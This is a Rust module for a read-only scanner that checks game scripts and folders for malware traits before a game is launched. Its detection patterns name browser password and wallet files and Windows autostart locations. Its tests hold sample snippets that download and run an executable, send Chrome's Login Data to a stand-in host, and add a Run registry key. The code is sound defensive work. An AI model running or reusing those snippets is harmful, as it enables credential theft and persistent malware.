//! Проверка игры до запуска: что её код умеет делать с компьютером.
//! Только чтение файлов. Это поиск известных признаков, а не антивирус:
//! чего проверка не прочитала, она честно считает отдельно.

use crate::detect::{Engine, Game};
use crate::pack::Pack;
use crate::rpa::Rpa;
use crate::{asar::Asar, files, godot, gres, kirikiri, project, rgss, rpgm, tyrano, unity, wolf, zip::Zip};
use regex::Regex;
use serde::Serialize;
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::fs::File;
use std::io::{Read, Seek, SeekFrom};
use std::path::Path;
use std::sync::OnceLock;

macro_rules! rx {
    ($e:expr) => {{
        static R: OnceLock<Regex> = OnceLock::new();
        R.get_or_init(|| Regex::new($e).unwrap())
    }};
}

#[derive(Debug, Clone, Serialize, PartialEq)]
pub struct Mark {
    pub kind: &'static str,
    /// 3: улики сходятся, так ведут себя вредные программы. 2: обычной игре такое не нужно.
    /// 1: встречается и в честных играх.
    pub level: u8,
    pub file: String,
    /// 0: номера строки нет, код собран.
    pub line: usize,
    pub count: usize,
    pub code: String,
    /// Подпись файла. По ней согласие «всё равно играть» отличает тот же файл от подменённого.
    pub stamp: String,
}

#[derive(Debug, Default, Serialize)]
pub struct Report {
    pub marks: Vec<Mark>,
    /// Сколько файлов с кодом прочитано и сколько прочитать не вышло.
    pub scripts: usize,
    pub unread: usize,
    /// Сколько файлов на диске просмотрено на спрятанные программы.
    pub files: usize,
}

fn level(kind: &str) -> u8 {
    match kind {
        // Тревогой они становятся, только когда рядом есть вторая улика: см. `check`
        "personal" | "auto" | "run" | "load" | "camera" | "hidden" | "fake" => 2,
        _ => 1,
    }
}

#[derive(Clone, Copy, PartialEq)]
enum Lang {
    Js,
    Py,
    Rb,
    Gd,
    Tjs,
}

type Rules = Vec<(&'static str, Regex)>;

/// Общее для всех языков: чужие пароли и автозапуск узнаются по путям.
fn rules(lang: Lang) -> &'static Rules {
    static ALL: OnceLock<[Rules; 5]> = OnceLock::new();
    let make = |own: &[(&'static str, &str)]| {
        let common = [
            ("personal", r#"(?i)[\\/'"]Login Data\b|cookies\.sqlite|\bwallet\.dat\b|Local Storage[\\/]+leveldb|\bkey4\.db\b"#),
            ("auto", r"(?i)CurrentVersion[\\/]+Run\b|Start Menu[\\/]+Programs[\\/]+Startup|\bschtasks\b"),
        ];
        own.iter().chain(&common).map(|(k, r)| (*k, Regex::new(r).unwrap())).collect()
    };
    let all = ALL.get_or_init(|| {
        [
            make(&[
                ("run", r"\bchild_process\b|\bWScript\.(?:Shell|CreateObject)|\bprocess\.binding\s*\("),
                ("open", r"\bshell\.open(?:Path|Item|External)\b|\bShell\.open(?:Item|External)\b"),
                ("net", r#"\brequire\(\s*\\*['"`](?:node:)?(?:https?|http2|net|dgram|tls|ws|axios|request|got|node-fetch)\\*['"`]\s*\)|\bfetch\(\s*\\*['"`]https?:|\bnew\s+WebSocket\(|\bsendBeacon\(|\.open\(\s*\\*['"`]\w+\\*['"`]\s*,\s*\\*['"`]https?:|\$\.(?:get|post|ajax|getScript|getJSON)\(\s*\\*['"`]https?:"#),
                ("camera", r"\bgetUserMedia\b|\bgetDisplayMedia\b|\bdesktopCapturer\b"),
                ("hidden", r"\beval\(\s*(?:window\.)?(?:atob|unescape|Buffer|String\.fromCharCode)\b|\bFunction\(\s*(?:atob|unescape|Buffer)\b"),
                ("tangled", r"\b_0x[0-9a-f]{4,}\b|\beval\(function\(p,a,c,k,e"),
                ("wipe", r"\brmdirSync\b|\brmSync\b|\brimraf\b"),
            ]),
            make(&[
                ("run", r"\bos\s*\.\s*(?:system|startfile|popen\d?|spawn[lv]\w*|exec[lv]\w*)\b|\bsubprocess\s*\.|\b(?:import|from)\s+(?:subprocess|commands)\b|\bShellExecute|\bWinExec\b|\bCreateProcess"),
                ("net", r"\b(?:import|from)\s+(?:urllib\w*|httplib\w*|http\.client|requests|socket|ftplib|smtplib|websocket\w*|aiohttp)\b|\bimport_module\(\s*['\x22](?:urllib|socket|requests)|\burllib2?\.(?:request|urlopen|urlretrieve)|\burlopen\(|\brequests\.(?:get|post)\(|\bsocket\.(?:socket|create_connection)\(|\brenpy\.fetch\("),
                ("load", r"\burlretrieve\b"),
                ("camera", r"\b(?:import|from)\s+(?:cv2|pyaudio|sounddevice|picamera|pynput|pyautogui)\b|\bpygame\.camera\b|\bImageGrab\b"),
                ("hidden", r"\b(?:exec|eval)\s*\(\s*(?:zlib|base64|marshal|codecs|bytes|bytearray|compile\(\s*(?:zlib|base64)|__import__)\b|\bmarshal\.loads\b"),
                ("system", r"\bctypes\s*\.|\b(?:import|from)\s+(?:ctypes|_?winreg)\b"),
                ("wipe", r"\brmtree\("),
            ]),
            make(&[
                ("run", r#"(?:^|[^\w.:'"])(?:Kernel\.)?(?:system|spawn|exec)\s*\(?\s*["']|\bIO\.popen\b|%x[\[({]|(?:^|[=(])\s*`[^`]+`|\bShellExecute|\bWinExec\b|\bCreateProcess"#),
                ("net", r"(?i)\bNet::HTTP\b|\bTCPSocket\b|\bUDPSocket\b|\bopen-uri\b|\bwininet\b|\bwinhttp\b|\bws2_32\b|\bwsock32\b"),
                ("load", r"\bURLDownloadToFile"),
                ("camera", r"(?i)\bavicap32\b|\bwaveInOpen\b"),
                ("hidden", r"\beval\s*\(?\s*(?:Zlib|Marshal|\[|\S+\.unpack)"),
                ("wipe", r"\bFileUtils\.rm_r|\bremove_entry\b"),
            ]),
            make(&[
                ("run", r"\bOS\.(?:execute|execute_with_pipe|create_process|create_instance)\b"),
                ("open", r"\bOS\.shell_open\b"),
                ("net", r"\bHTTPRequest\b|\bHTTPClient\b|\bStreamPeerTCP\b|\bStreamPeerTLS\b|\bPacketPeerUDP\b|\bWebSocket(?:Peer|Client)\b|\bTCPServer\b|\bTCP_Server\b|\bUDPServer\b"),
                ("load", r"\bdownload_file\b"),
                ("camera", r"\bCameraServer\b|\bCameraFeed\b|\bAudioStreamMicrophone\b"),
                ("system", r"\bload_resource_pack\b"),
                ("wipe", r"\bOS\.move_to_trash\b"),
            ]),
            make(&[
                ("run", r"\bSystem\.shellExecute\b|\bcommandExecute\b"),
                ("net", r"\bHttpRequest\b|\bhttprequest\.dll\b|\bXMLHttpRequest\b"),
                ("system", r"\bWIN32OLE\b|\bwin32ole\.dll\b"),
                ("wipe", r"\bStorages\.(?:deleteFile|removeDirectory)\b"),
            ]),
        ]
    });
    &all[lang as usize]
}

/// Кусок строки вокруг находки: по нему человек поймёт, о чём речь.
fn piece(line: &str, at: usize) -> String {
    let near = |mut i: usize| {
        while !line.is_char_boundary(i) {
            i -= 1;
        }
        i
    };
    let from = near(at.saturating_sub(30));
    let s: String = line[from..].chars().take(140).collect();
    s.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// Обращение к самому компьютеру, а не в интернет: так работает и наш мост.
fn local(line: &str, at: usize) -> bool {
    let near: String = line[at..].chars().take(90).collect();
    near.contains("127.0.0.1") || near.contains("//localhost")
}

/// Что ещё умеет файл с находкой. Одно совпадение слов ничего не доказывает: плагин, который
/// пишет сохранения, проверяет обновления и открывает сайт автора, выглядит так же, как загрузчик.
#[derive(Default, Clone, Copy)]
struct Proof {
    net: bool,
    writes: bool,
    /// В коде названа программа Windows или есть код, который прячется от чтения.
    program: bool,
}

#[derive(Default)]
struct Scan {
    r: Report,
    proof: HashMap<String, Proof>,
}

impl Scan {
    fn mark(&mut self, kind: &'static str, file: &str, line: usize, code: String) {
        // `.rpy` и собранный из него `.rpyc` это один и тот же код
        let same = |a: &str| a.strip_suffix('c').filter(|s| s.ends_with(".rpy") || s.ends_with(".rpym") || s.ends_with(".py")).unwrap_or(a).to_string();
        if let Some(m) = self.r.marks.iter_mut().rev().find(|m| m.kind == kind && same(&m.file) == same(file)) {
            if m.file == file {
                m.count += 1;
            } else if m.line == 0 && line > 0 {
                *m = Mark { kind, level: level(kind), file: file.into(), line, count: 1, code, stamp: String::new() };
            }
            return;
        }
        self.r.marks.push(Mark { kind, level: level(kind), file: file.into(), line, count: 1, code, stamp: String::new() });
    }

    fn code(&mut self, lang: Lang, file: &str, text: &str, numbered: bool) {
        self.r.scripts += 1;
        let (mut net, mut url) = (None, None);
        // «Login Data» бывает и просто надписью в меню: файл паролей ищут рядом с именем браузера
        let browser = rx!(r"(?i)User Data|Chrom|Opera|Brave|Yandex|Microsoft[\\/]+Edge").is_match(text);
        for (n, line) in text.lines().enumerate() {
            let t = line.trim_start();
            if t.starts_with(if matches!(lang, Lang::Js | Lang::Tjs) { "//" } else { "#" }) {
                continue;
            }
            let no = if numbered { n + 1 } else { 0 };
            for (kind, rx) in rules(lang) {
                for m in rx.find_iter(line) {
                    if *kind == "personal" && !browser && m.as_str().to_lowercase().ends_with("login data") {
                        continue;
                    }
                    if *kind == "net" {
                        if local(line, m.start()) {
                            continue;
                        }
                        net.get_or_insert((no, piece(line, m.start())));
                    }
                    self.mark(kind, file, no, piece(line, m.start()));
                }
            }
            if lang == Lang::Js && url.is_none() {
                let out = |m: &regex::Match| !local(line, m.start()) && !line[m.start()..].contains("w3.org");
                url = rx!(r#"['"`]https?://"#).find_iter(line).find(out).map(|m| (no, piece(line, m.start())));
            }
        }
        // Адрес часто лежит в переменной, а запрос стоит в другой строке
        if net.is_none() && url.is_some() && rx!(r"\bfetch\(|\bXMLHttpRequest\b|\$\.ajax\(").is_match(text) {
            let (no, code) = url.unwrap();
            net = Some((no, code.clone()));
            self.mark("net", file, no, code);
        }
        let writes = match lang {
            Lang::Js => rx!(r"\bcreateWriteStream\b|\bwriteFile(?:Sync)?\b").is_match(text),
            Lang::Py => rx!(r#"\bopen\([^)\n]*,\s*['"][wa]b?\+?['"]"#).is_match(text),
            _ => false,
        };
        // Имена самого движка и браузеров стоят и в честном коде: им открывают сайт или игру заново
        let own = |n: &str| matches!(n.to_lowercase().as_str(), "explorer" | "game" | "nw" | "steam" | "chrome" | "firefox" | "msedge" | "notepad");
        let program = rx!(r#"(?i)([\w-]*)\.(?:exe|scr|bat|cmd|ps1|vbs|hta|msi)\b"#).captures_iter(text).any(|c| !own(&c[1]))
            || rx!(r"(?i)\bpowershell\b").is_match(text)
            || self.r.marks.iter().any(|m| m.kind == "hidden" && m.file == file);
        self.proof.insert(file.into(), Proof { net: net.is_some() || self.r.marks.iter().any(|m| m.kind == "load" && m.file == file), writes, program });
        if let (Some((no, code)), true) = (net, writes) {
            self.mark("load", file, no, code);
        }
        let stamp = hex(Sha256::digest(text));
        for m in self.r.marks.iter_mut().filter(|m| m.file == file) {
            m.stamp = stamp.clone();
        }
    }

    /// Файл с кодом по его имени. `None` вместо данных: прочитать не вышло.
    fn file(&mut self, name: &str, data: Option<Vec<u8>>) {
        let e = files::ext(Path::new(name));
        let lang = match e.as_str() {
            "js" | "mjs" | "cjs" | "html" | "htm" | "ks" | "json" => Lang::Js,
            "rpy" | "rpym" | "rpyc" | "rpymc" | "py" | "pyc" | "pyo" => Lang::Py,
            "rb" | "rxdata" | "rvdata" | "rvdata2" => Lang::Rb,
            "gd" | "gdc" | "gde" | "tscn" => Lang::Gd,
            _ => return,
        };
        let Some(d) = data else { return self.r.unread += 1 };
        let mut numbered = matches!(e.as_str(), "js" | "mjs" | "cjs" | "html" | "htm" | "ks" | "rpy" | "rpym" | "py" | "rb" | "gd" | "tscn");
        let text = match e.as_str() {
            "rpyc" | "rpymc" => ob_renpy_rpyc::code(&d).ok().map(|v| v.join("\n")),
            "gdc" | "gde" => gres::code(&d).map(|(t, lines)| {
                numbered = lines;
                t
            }),
            _ => Some(tyrano::text(&d)),
        };
        match text {
            Some(t) => self.code(lang, name, &t, numbered),
            None => self.r.unread += 1,
        }
    }

    fn packed(&mut self, pack: &str, name: &str) {
        if runs(&files::ext(Path::new(name))) {
            self.mark("fake", &format!("{pack}: {name}"), 0, String::new());
        }
    }
}

/// То, что Windows запускает двойным щелчком.
fn runs(ext: &str) -> bool {
    matches!(ext, "exe" | "scr" | "com" | "pif" | "msi" | "hta") || script(ext)
}
fn script(ext: &str) -> bool {
    matches!(ext, "bat" | "cmd" | "vbs" | "vbe" | "ps1" | "wsf" | "jse" | "reg" | "lnk")
}

/// Программа Windows под чужим именем: «картинка», которая на деле exe.
fn program(p: &Path) -> bool {
    let read = || -> std::io::Result<bool> {
        let mut f = File::open(p)?;
        let mut h = [0; 64];
        f.read_exact(&mut h)?;
        if &h[..2] != b"MZ" {
            return Ok(false);
        }
        f.seek(SeekFrom::Start(u32::from_le_bytes(h[60..].try_into().unwrap()) as u64))?;
        let mut s = [0; 4];
        f.read_exact(&mut s)?;
        Ok(&s == b"PE\0\0")
    };
    read().unwrap_or(false)
}

/// Файлы на диске: лишние программы, командные файлы, программы под чужим именем.
fn disk(s: &mut Scan, game: &Game) {
    let known = rx!(r"(?i)^(?:notification_helper|nwjc?|chromedriver|payload|pythonw?|zsync(?:make)?|crashpad_handler|unitycrashhandler\d*|elevate|game(?:pro)?|config|editor|unins\w*|dxwebsetup|dxsetup|vc_?redist.*|createdump)\.exe$");
    let libs = rx!(r"(?i)^(?:rgss.*|d3d.*|libegl|libglesv2|ffmpeg.*|node|nw.*|vk_swiftshader|vulkan-1|dxcompiler|dxil|steam_api(?:64)?|sdk?encryptedappticket.*|libgcc.*|libstdc.*|libwinpthread.*|libpython.*|python\d*|librenpython|msvc.*|vcruntime.*|ucrtbase.*|api-ms.*|openal.*|soft_oal|gugurusmf.*|guruguru.*|chrome.*|natives_blob|swiftshader.*|wing|ruby.*|zlib.*)\.dll$");
    let stem = game.start.file_stem().unwrap_or_default().to_string_lossy().to_lowercase();
    for p in files::walk(&game.root) {
        let rel = p.strip_prefix(&game.root).unwrap_or(&p).to_string_lossy().replace('\\', "/");
        if rel.starts_with(project::DIR) {
            continue;
        }
        s.r.files += 1;
        let name = p.file_name().unwrap_or_default().to_string_lossy().to_lowercase();
        let e = files::ext(&p);
        // Папка lib у Ren'Py это сам движок: десятки его программ и библиотек
        let engine = game.engine == Engine::Renpy && rel.starts_with("lib/") || game.engine == Engine::Unity && (rel.contains("_Data/Managed/") || rel.starts_with("MonoBleedingEdge/") || matches!(name.as_str(), "unityplayer.dll" | "gameassembly.dll" | "baselib.dll") || rel == "version.dll" && unity::native_is_ours(&p))
            || game.engine == Engine::Unreal && (rel.starts_with("Engine/Binaries/") || rel.starts_with("Engine/Extras/Redist/") || rel.contains("/Binaries/Win64/") && name.ends_with("-shipping.exe"));
        match e.as_str() {
            _ if script(&e) => s.mark("script", &rel, 0, String::new()),
            "exe" => {
                let own = name.trim_end_matches(".exe").trim_end_matches("-32").trim_end_matches(".console").trim_end_matches("_ob") == stem;
                if !own && !engine && !known.is_match(&name) {
                    s.mark("exe", &rel, 0, String::new());
                }
            }
            _ if runs(&e) => s.mark("exe", &rel, 0, String::new()),
            "dll" => {
                if !engine && !libs.is_match(&name) {
                    s.mark("dll", &rel, 0, String::new());
                }
            }
            "node" | "pyd" | "so" | "ocx" | "ax" | "cpl" | "sys" | "drv" | "mui" | "ob_backup" => {}
            _ => {
                if program(&p) {
                    s.mark("fake", &rel, 0, String::new());
                }
            }
        }
    }
}

fn hex(d: impl AsRef<[u8]>) -> String {
    d.as_ref().iter().take(16).map(|b| format!("{b:02x}")).collect()
}

/// Подпись файла по его содержимому. Читаем частями: программы бывают на сотни мегабайт.
fn stamp(p: &Path) -> std::io::Result<String> {
    let (mut f, mut h, mut part) = (File::open(p)?, Sha256::new(), vec![0; 1 << 20]);
    loop {
        match f.read(&mut part)? {
            0 => return Ok(hex(h.finalize())),
            n => h.update(&part[..n]),
        }
    }
}

/// Подписи находок без кода. Архив целиком не читаем, он бывает на гигабайты: хватает размера и времени.
fn stamps(s: &mut Scan, game: &Game) {
    let mut all = None;
    for m in s.r.marks.iter_mut().filter(|m| m.stamp.is_empty()) {
        if let Ok(v) = stamp(&game.root.join(&m.file)) {
            m.stamp = v;
            continue;
        }
        let Some((pack, _)) = m.file.split_once(": ") else { continue };
        let all = all.get_or_insert_with(|| files::walk(&game.root));
        let mine = |p: &&std::path::PathBuf| p.ends_with(pack) || pack == "pck" && (files::ext(p) == "pck" || **p == game.start);
        let seen: Vec<String> = all.iter().filter(mine).filter_map(|p| p.metadata().ok()).map(|d| format!("{} {:?}", d.len(), d.modified().ok())).collect();
        if !seen.is_empty() {
            m.stamp = hex(Sha256::digest(seen.join("\n")));
        }
    }
}

/// Файлы с кодом из папки. Прочитанное из папки важнее архива.
fn folder(s: &mut Scan, dir: &Path, prefix: &str, want: impl Fn(&str) -> bool) {
    for p in files::walk(dir) {
        let rel = p.strip_prefix(dir).unwrap_or(&p).to_string_lossy().replace('\\', "/");
        if !rel.starts_with(project::DIR) && want(&rel) {
            s.file(&format!("{prefix}{rel}"), std::fs::read(&p).ok());
        }
    }
}

fn ends(name: &str, list: &[&str]) -> bool {
    list.contains(&files::ext(Path::new(name)).as_str())
}

const WEB: [&str; 6] = ["js", "mjs", "cjs", "html", "htm", "ks"];

pub fn check(game: &Game) -> Report {
    let mut s = Scan::default();
    let root = &game.root;
    match game.engine {
        // Рядом с html лежат личные файлы человека: смотрим только саму игру
        Engine::Twine => s.file(&game.start.file_name().unwrap_or_default().to_string_lossy(), std::fs::read(&game.start).ok()),
        // Код QSP исполняет наш движок: файлы, программы и сеть ему недоступны
        Engine::Qsp => {}
        Engine::Rpgm => {
            let b = rpgm::base(root);
            // В командах карты автор тоже может писать код
            folder(&mut s, &b, "", |n| ends(n, &WEB) || n.starts_with("data/") && ends(n, &["json"]));
        }
        Engine::Renpy => {
            let dir = root.join("game");
            let code = |n: &str| ends(n, &["rpy", "rpym", "rpyc", "rpymc", "py", "pyc", "pyo"]);
            // Эти файлы наши: перед каждым запуском программа пишет их заново
            folder(&mut s, &dir, "game/", |n| code(n) && !n.starts_with("ob_octopus") && !n.starts_with("cache/") && !n.starts_with("saves/"));
            for p in files::walk(&dir).iter().filter(|p| crate::rpa::is(p)) {
                let name = p.strip_prefix(&dir).unwrap_or(p).to_string_lossy().replace('\\', "/");
                let Ok(a) = Rpa::open(p) else {
                    s.r.unread += 1;
                    continue;
                };
                for n in a.index.keys() {
                    s.packed(&name, n);
                    if code(n) {
                        s.file(&format!("{name}: {n}"), a.read(n).ok());
                    }
                }
            }
        }
        Engine::Rgss => {
            for (name, text) in rgss::sources(game) {
                match text {
                    Some(t) => s.code(Lang::Rb, &name, &t, true),
                    None => s.r.unread += 1,
                }
            }
            folder(&mut s, root, "", |n| ends(n, &["rb"]));
        }
        Engine::Godot => match godot::open(game) {
            Ok(p) if !p.locked => {
                for n in p.index.keys() {
                    s.packed("pck", n);
                    if ends(n, &["gd", "gdc", "gde", "tscn"]) {
                        s.file(n, p.read(n).ok());
                    } else if ends(n, &["cs"]) {
                        // Игра на C#: её код лежит в библиотеке, читать её мы не умеем
                        s.r.unread += 1;
                    }
                }
            }
            _ => s.r.unread += 1,
        },
        Engine::Tyrano => {
            folder(&mut s, root, "", |n| ends(n, &WEB));
            let mut packs: Vec<(String, Pack)> = vec![];
            if let Ok(a) = Asar::open(&root.join("resources/app.asar")) {
                packs.push(("app.asar".into(), Pack::Asar(a)));
            }
            for p in [root.join("package.nw"), game.start.clone()] {
                packs.extend(Zip::open(&p).map(|z| (p.file_name().unwrap_or_default().to_string_lossy().into_owned(), Pack::Zip(z))));
            }
            for (name, p) in &packs {
                for (n, _) in p.list() {
                    s.packed(name, &n);
                    if ends(&n, &WEB) {
                        s.file(&format!("{name}: {n}"), p.read(&n).ok());
                    }
                }
            }
        }
        // Код игры скомпилирован, читать его мы не умеем: так и говорим
        Engine::Unity => s.r.unread += files::walk(root).iter().filter(|p| p.file_name().is_some_and(|n| {
            let n = n.to_string_lossy();
            n.starts_with("Assembly-") || n == "GameAssembly.dll"
        })).count(),
        // Скриптов нет совсем, остаются только файлы на диске
        Engine::Rm2k => {}
        // Код игры скомпилирован, а сценарии лежат в архивах движка в его собственном виде
        Engine::Unreal => s.r.unread += files::walk(root).iter().filter(|p| files::ext(p) == "pak").count(),
        Engine::Kirikiri => {
            let site = kirikiri::Site::open(root, &game.start);
            for (pack, n) in site.packed() {
                s.packed(&pack, &n);
            }
            for (n, t) in site.sources() {
                match t {
                    Some(t) => s.code(Lang::Tjs, &n, &t, true),
                    None => s.r.unread += 1,
                }
            }
        }
        // Скриптов у Wolf RPG нет, проверять можно только файлы
        Engine::Wolf => {
            for (name, p) in wolf::packs(root) {
                for (n, _) in Pack::Dxa(p).list() {
                    s.packed(&name, &n);
                }
            }
        }
    }
    if !game.engine.hosted() {
        disk(&mut s, game);
        stamps(&mut s, game);
    }
    let (mut r, proof) = (s.r, s.proof);
    let has: Vec<(&'static str, String)> = r.marks.iter().map(|m| (m.kind, m.file.clone())).collect();
    for m in &mut r.marks {
        let with = |k: &str| has.iter().any(|(kind, file)| *kind == k && *file == m.file);
        let p = proof.get(&m.file).copied().unwrap_or_default();
        let sure = match m.kind {
            // Скачать программу и тут же запустить: так ведёт себя загрузчик вирусов
            "run" => with("load") && p.program,
            "load" => with("run") && p.program,
            // Найти пароли мало: их ещё надо отправить или вынести чужой программой
            "personal" => p.net || with("run") || with("hidden"),
            // Автозапуск прописывают командой, библиотекой Windows или файлом в нужной папке
            "auto" => with("run") || with("system") || p.writes,
            _ => false,
        };
        if sure {
            m.level = 3;
        }
    }
    // Сколько мест с одинаковым ответом, видно по счётчику, а важное идёт первым
    r.marks.sort_by(|a, b| b.level.cmp(&a.level).then_with(|| a.file.cmp(&b.file)));
    r
}

/// Номер правил. Растёт, когда находки стали оцениваться иначе: прежний ответ о коде больше не годится.
pub const RULES: u32 = 2;

/// О чём говорим человеку. Третий уровень это тревога, остальное спокойная заметка.
pub fn told(marks: Vec<Mark>) -> Vec<Mark> {
    let run: Vec<String> = marks.iter().filter(|m| m.kind == "run").map(|m| m.file.clone()).collect();
    marks.into_iter().filter(|m| m.level > 2 || matches!(m.kind, "personal" | "auto") || m.kind == "load" && run.contains(&m.file)).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn kinds(lang: Lang, t: &str) -> Vec<&'static str> {
        let mut s = Scan::default();
        s.code(lang, "a", t, true);
        s.r.marks.iter().map(|m| m.kind).collect()
    }

    #[test]
    fn own_hooks_are_clean() {
        // Своих скриптов программа не боится: они говорят только с этим компьютером
        for (l, t) in [
            (Lang::Js, include_str!("../hooks/rpgmaker.js")),
            (Lang::Js, include_str!("../hooks/tyrano.js")),
            (Lang::Js, include_str!("../hooks/electron.js")),
            (Lang::Js, include_str!("../hooks/twine.js")),
            (Lang::Rb, include_str!("../hooks/rgss_hook.rb")),
        ] {
            assert_eq!(kinds(l, t), Vec::<&str>::new());
        }
    }

    #[test]
    fn finds_what_code_can_do() {
        for (l, t, want) in [
            (Lang::Js, "const c = require('child_process');", vec!["run"]),
            (Lang::Js, r#"{"code":355,"parameters":["require(\"child_process\").exec(x)"]}"#, vec!["run"]),
            (Lang::Js, "var u = 'https://site.example/a.exe';\nfetch(u).then(b => fs.writeFileSync('a.exe', b))", vec!["net", "load"]),
            (Lang::Js, "navigator.mediaDevices.getUserMedia({video: true})", vec!["camera"]),
            (Lang::Js, "eval(atob('eA=='))", vec!["hidden"]),
            (Lang::Js, "var x = 1; // http\n// require('child_process')\nfetch('data/Map001.json'); var ns = 'http://www.w3.org/2000/svg';", vec![]),
            (Lang::Js, "fetch('http://127.0.0.1:5000/x')", vec![]),
            (Lang::Js, "fs.writeFileSync(p, save); new XMLHttpRequest()", vec![]),
            (Lang::Py, "$ os.system('x')", vec!["run"]),
            (Lang::Py, "import urllib2\nopen('a', 'wb').write(urllib2.urlopen(u).read())", vec!["net", "load"]),
            (Lang::Py, "exec(zlib.decompress(d))", vec!["hidden"]),
            (Lang::Py, "e \"The subprocess and socket requests failed.\"\n$ system.points = 1\nimport os\nos.path.join(a, b)", vec![]),
            (Lang::Rb, "system(\"start x\")", vec!["run"]),
            (Lang::Rb, "Win32API.new('urlmon', 'URLDownloadToFileA', 'pppll', 'l')", vec!["load"]),
            (Lang::Rb, "$data_system.name\nWin32API.new('user32', 'GetAsyncKeyState', 'i', 'i')\n@system = \"x\"\n$game_system.exec\nWin32API.new('kernel32', 'GetPrivateProfileString', 'pppplp', 'l')", vec![]),
            (Lang::Gd, "OS.execute(\"x\", [])", vec!["run"]),
            (Lang::Gd, "AnimationPlayer.execute", vec![]),
            (Lang::Py, "p = 'C:/x/Google/Chrome/User Data/Default/Login Data'", vec!["personal"]),
        ] {
            assert_eq!(kinds(l, t), want, "{t}");
        }
    }

    #[test]
    fn words_alone_are_not_proof() {
        let d = tempfile::tempdir().unwrap();
        let game = Game { root: d.path().into(), start: d.path().join("Game.exe"), engine: Engine::Rpgm, name: String::new(), label: String::new() };
        // (код, уровни того, о чём скажем человеку)
        for (t, want) in [
            // Честные плагины: обновление, сайт автора, сохранения, старый способ запроса
            ("fetch('https://site.example/v.json'); fs.writeFileSync('save/a.json', s); require('child_process').exec('start https://site.example')", vec![2]),
            ("fetch('https://site.example/v'); fs.writeFileSync(p, s); require('child_process').spawn('explorer.exe', [dir])", vec![2]),
            ("new ActiveXObject('Microsoft.XMLHTTP'); fetch('https://site.example/v'); fs.writeFileSync(p, s)", vec![]),
            ("var title = 'Login Data'; fetch('https://site.example/v')", vec![]),
            ("require('child_process').exec('x.exe')", vec![]),
            ("var k = 'HKCU/Software/Microsoft/Windows/CurrentVersion/Run'", vec![2]),
            // Улики сходятся
            ("fetch('https://site.example/a').then(b => fs.writeFileSync('a.exe', b)); require('child_process').exec('a.exe')", vec![3, 3]),
            ("fetch('https://site.example/a').then(b => fs.writeFileSync(n, b)); require('child_process').exec(n); eval(atob(x))", vec![3, 3]),
            ("fetch('https://site.example/a').then(b => fs.writeFileSync(n, b)); require('child_process').exec('powershell ' + n)", vec![3, 3]),
            ("p = path.join(app, 'Google/Chrome/User Data/Default', 'Login Data'); fetch('https://site.example', {body: read(p)})", vec![3]),
            ("require('child_process').exec('reg add HKCU/Software/Microsoft/Windows/CurrentVersion/Run /d x')", vec![3]),
        ] {
            std::fs::write(d.path().join("a.js"), t).unwrap();
            assert_eq!(told(check(&game).marks).iter().map(|m| m.level).collect::<Vec<_>>(), want, "{t}");
        }
    }

    #[test]
    fn stamp_follows_the_file() {
        let stamp = |t: &str| {
            let mut s = Scan::default();
            s.code(Lang::Py, "a", t, true);
            s.r.marks[0].stamp.clone()
        };
        // Отметка человека держится на этой подписи: любое изменение файла должно её менять
        let a = stamp("os.system('x')\n");
        assert!(!a.is_empty() && a == stamp("os.system('x')\n"));
        assert_ne!(a, stamp("os.system('x')\ny = 1\n"));
    }

    #[test]
    fn minified_line_is_not_excused_by_localhost() {
        let far = " ".repeat(200);
        assert_eq!(kinds(Lang::Js, &format!("fetch('https://site.example');{far}'http://127.0.0.1'")), ["net"]);
        assert!(kinds(Lang::Js, &format!("ж{far}require('child_process')")).contains(&"run"));
    }
}
